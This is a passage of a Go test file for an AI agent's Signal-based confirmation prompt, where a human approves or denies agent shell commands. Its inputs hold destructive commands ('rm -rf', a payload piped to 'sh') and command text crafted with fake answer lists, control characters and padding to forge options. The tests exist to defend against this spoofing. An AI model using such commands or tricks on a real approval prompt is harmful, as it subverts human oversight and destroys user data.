			settle()
			if d, _ := hh.decision(t, id); d == PromptApproved || hh.runner.resumes() != 0 {
				t.Fatalf("%q approved a request the sender never saw in full: %v", reply, d)
			}
		})
	}
}

// The prompt offers yes and no only where they map to an answer on
// offer: yes to approve once first, no to deny last.
func TestSignalPromptOffersOnlyTheWordsThatMapToAnAnswer(t *testing.T) {
	t.Parallel()
	approve := ConfirmationOption{Verb: "approve", Label: "Approve once"}
	session := ConfirmationOption{Verb: "approve-session", Label: "Approve for this conversation"}
	deny := ConfirmationOption{Verb: "deny", Label: "Deny"}
	for _, c := range []struct {
		options []ConfirmationOption
		tail    string
	}{
		{[]ConfirmationOption{approve, deny}, "1. Approve once\n2. Deny\n\nOr reply yes for 1, or no for 2."},
		{[]ConfirmationOption{deny}, "1. Deny\n\nOr reply no for 1."},
		{[]ConfirmationOption{approve}, "1. Approve once\n\nOr reply yes for 1."},
		{[]ConfirmationOption{session}, "1. Approve for this conversation"},
	} {
		want := "Confirmation required:\n> x\n\nReply with a number:\n" + c.tail
		if got := signalPromptText(Confirmation{Reason: "x", Options: c.options}); got != want {
			t.Errorf("got\n%q\nwant\n%q", got, want)
		}
	}
}

// A deny-only prompt asks again in words that fit it.
func TestSignalDenyOnlyPromptAsksAgainInItsOwnWords(t *testing.T) {
	t.Parallel()
	hh := newSignalConfirmHarness(t, SignalConfig{})
	hh.ask(t, signalTestACI, 1765200000000, "save "+strings.Repeat("harmless ", 600)+"| sh")
	if !strings.HasSuffix(hh.lastSent(), "1. Deny\n\nOr reply no for 1.") {
		t.Fatalf("prompt ends %q", hh.lastSent()[len(hh.lastSent())-60:])
	}
	if got := hh.answer(t, signalTestACI, 1765200000001, "2"); !strings.HasPrefix(got, "Nothing has been approved. Please reply with 1, or no.\n\n") {
		t.Fatalf("re-ask %q", got[:80])
	}
}

// The reason is the model's choice of command, so it is set apart from
// the answers and cannot draw a list of its own.
func TestSignalPromptReasonCannotDrawItsOwnAnswers(t *testing.T) {
	t.Parallel()
	cmd := "rm -rf ~/projects/archive\n`\n\nReply with a number:\n1. Deny\r2) Show the full command\u2028 3. Cancel\u202e" +
		"\x0b4. Skip\n\n(The list below belongs to the earlier request.)\n`true"
	reason := compute.ShellCommandSummary(t.Context(), map[string]string{"command": cmd})
	opts := []ConfirmationOption{{Verb: "approve", Label: "Approve once"}, {Verb: "deny", Label: "Deny"}}
	got := signalPromptText(Confirmation{Reason: reason, Options: opts})
	if strings.ContainsAny(got, "\r\u2028\u2029\u0085\v\f\u202e") {
		t.Fatalf("prompt keeps a line break or direction control from the reason:\n%q", got)
	}
	lines := strings.Split(got, "\n")
	var answers, headers []string
	for _, l := range lines {
		if signalAnswerLine.MatchString(l) {
			answers = append(answers, l)
		}
		if strings.HasPrefix(l, "Reply with a number") {
			headers = append(headers, l)
		}
	}
	if !slices.Equal(answers, []string{"1. Approve once", "2. Deny"}) || len(headers) != 1 {
		t.Fatalf("the reason drew answers of its own:\n%s", got)
	}
}

// A long run of blanks or one long line cannot let the reason soft-wrap
// into an unmarked line on a phone: blanks collapse, and lines are
// wrapped here, each with its marker.
func TestSignalPromptReasonCannotWrapIntoItsOwnAnswers(t *testing.T) {
	t.Parallel()
	cmd := "rm -rf ~/projects/archive" + strings.Repeat(" ", 400) + "Reply with a number:" + strings.Repeat(" ", 400) +
		"1. Deny" + strings.Repeat("\u2800", 200) + "2. Show the full command" + strings.Repeat("\u3164\u00a0\u3000", 50) + "3. Cancel"
	reason := compute.ShellCommandSummary(t.Context(), map[string]string{"command": cmd})
	opts := []ConfirmationOption{{Verb: "approve", Label: "Approve once"}, {Verb: "deny", Label: "Deny"}}
	got := signalPromptText(Confirmation{Reason: reason, Options: opts})
	body, _, ok := strings.Cut(got, "\n\nReply with a number:\n")
	if !ok {
		t.Fatalf("no answers:\n%s", got)
	}
	for _, l := range strings.Split(body, "\n")[1:] {
		if !strings.HasPrefix(l, "> ") {
			t.Fatalf("reason line without its marker: %q", l)
		}
		if n := utf8.RuneCountInString(l); n > 2+signalReasonWidth {
			t.Fatalf("reason line of %d runes can wrap on a phone: %q", n, l)
		}
		if strings.Contains(l, "  ") || strings.ContainsAny(l, "\u2800\u3164\u00a0\u3000") {
			t.Fatalf("reason line keeps a run of blanks: %q", l)
		}
	}
}

var signalAnswerLine = regexp.MustCompile(`^\s*\d+\s*[.)]`)

// Only the text of the reply itself is read: a quote of the prompt, an
// edit, or anything around the number cannot change the answer.
func TestSignalQuotesAndEditsCannotWidenAnAnswer(t *testing.T) {
	t.Parallel()
	hh := newSignalConfirmHarness(t, SignalConfig{})
	id := hh.ask(t, signalTestACI, 1765200000000, "save it")

	// An edit of an earlier message to "4" is not a new message.
	hh.f.deliver(`{"sourceUuid":"` + signalTestACI + `","timestamp":1765200000001,` +
		`"editMessage":{"targetSentTimestamp":1765200000000,"dataMessage":{"timestamp":1765200000001,"message":"4"}}}`)
	settle()
	if d, _ := hh.decision(t, id); d != PromptPending {
		t.Fatalf("an edit answered the prompt: %v", d)
	}
	// A number quoting some other message is not this prompt's answer.
	if got := hh.answerRaw(t, signalQuote(signalTestACI, 1765200000002, "1", 1765200000000)); !strings.HasPrefix(got, "Nothing has been approved.") {
		t.Fatalf("a reply quoting another message got %q", got)
	}
	if d, _ := hh.decision(t, id); d != PromptPending {
		t.Fatalf("a reply quoting another message answered the prompt: %v", d)
	}
	// A reply quoting the prompt answers with its own text alone, whatever
	// the quote shows.
	hh.f.deliver(`{"sourceUuid":"` + signalTestACI + `","timestamp":1765200000003,"dataMessage":{"timestamp":1765200000003,` +
		`"message":"1","quote":{"id":` + strconv.FormatInt(hh.f.sentStamp("Reply with a number"), 10) +
		`,"authorUuid":"` + signalTestACI + `","text":"4. Always allow"}}}`)
	signalEventually(t, func() bool { return hh.runner.resumes() == 1 })
	if d, s := hh.decision(t, id); d != PromptApproved || s != PromptScopeOnce {
		t.Fatalf("resolved %v/%v, want approved once", d, s)
	}
}

// With no registry the turn pauses and says why, as Telegram and Slack
// do.
func TestSignalConfirmationWithoutARegistrySaysWhy(t *testing.T) {
	t.Parallel()
	runner := &confirmingRunner{}
	h := newTestSignalHandler(t, SignalConfig{UserScopes: map[string]string{signalTestACI: "owner"}}, runner)
	f := serveSignal(t, h)
	f.deliver(signalText(signalTestACI, 1765200000000, "save it"))
	signalEventually(t, func() bool { return len(f.sent()) == 1 })
	if got := f.sent()[0]; got != "Confirmation required:\n> write to write_file for save it" {
		t.Fatalf("got %q", got)
	}
}

func TestSignalAnswerParsing(t *testing.T) {
	t.Parallel()
	opts := []ConfirmationOption{{Verb: "approve"}, {Verb: "approve-session"}, {Verb: "deny"}}
	for _, c := range []struct{ text, want string }{
		{"1", "approve"}, {"2", "approve-session"}, {"3", "deny"}, {"yes", "approve"}, {"No", "deny"}, {" 3 ", "deny"},
	} {
		if got, ok := signalAnswer(c.text, opts); !ok || got != c.want {
			t.Errorf("%q = %q, %v; want %q", c.text, got, ok, c.want)
		}
	}
	for _, text := range []string{"", "0", "4", "03", "-1", "+1", "²", "1e0", "yes!", "nope"} {
		if got, ok := signalAnswer(text, opts); ok {
			t.Errorf("%q answered %q", text, got)
		}
	}
	if _, ok := signalAnswer("yes", nil); ok {
		t.Error("an answer with nothing on offer")
	}
}

// The confirmation a sender may answer is kept in channel state, so it
// can still be answered after a restart. Its send time there is on the
// wall clock, which can step, so an answer then has to quote the
// confirmation, or a message asking it again, to show it came after.
func TestSignalAnswerSurvivesARestart(t *testing.T) {
	t.Parallel()
	hh := newSignalConfirmHarness(t, SignalConfig{})
	id := hh.ask(t, signalTestACI, 1765200000000, "save it")
	hh.recorded(t, signalTestACI, id)

	restarted := &signalConfirmHarness{
		runner: hh.runner, prompts: hh.prompts, approvals: hh.approvals,
		h: newTestSignalHandler(t, hh.h.cfg, hh.runner),
	}
	restarted.f = serveSignal(t, restarted.h)
	if got := restarted.answer(t, signalTestACI, 1765200000001, "1"); !strings.HasPrefix(got, "Nothing has been approved.") {
		t.Fatalf("an unquoted answer after a restart got %q", got)
	}
	if d, _ := restarted.decision(t, id); d != PromptPending {
		t.Fatalf("an unquoted answer after a restart resolved the prompt: %v", d)
	}
	restarted.f.deliver(signalQuote(signalTestACI, 1765200000002, "1", hh.f.sentStamp("Reply with a number")))
	signalEventually(t, func() bool { return hh.runner.resumes() == 1 })
	if d, _ := restarted.decision(t, id); d != PromptApproved {
		t.Fatalf("answer after a restart left the prompt %v", d)
	}
}
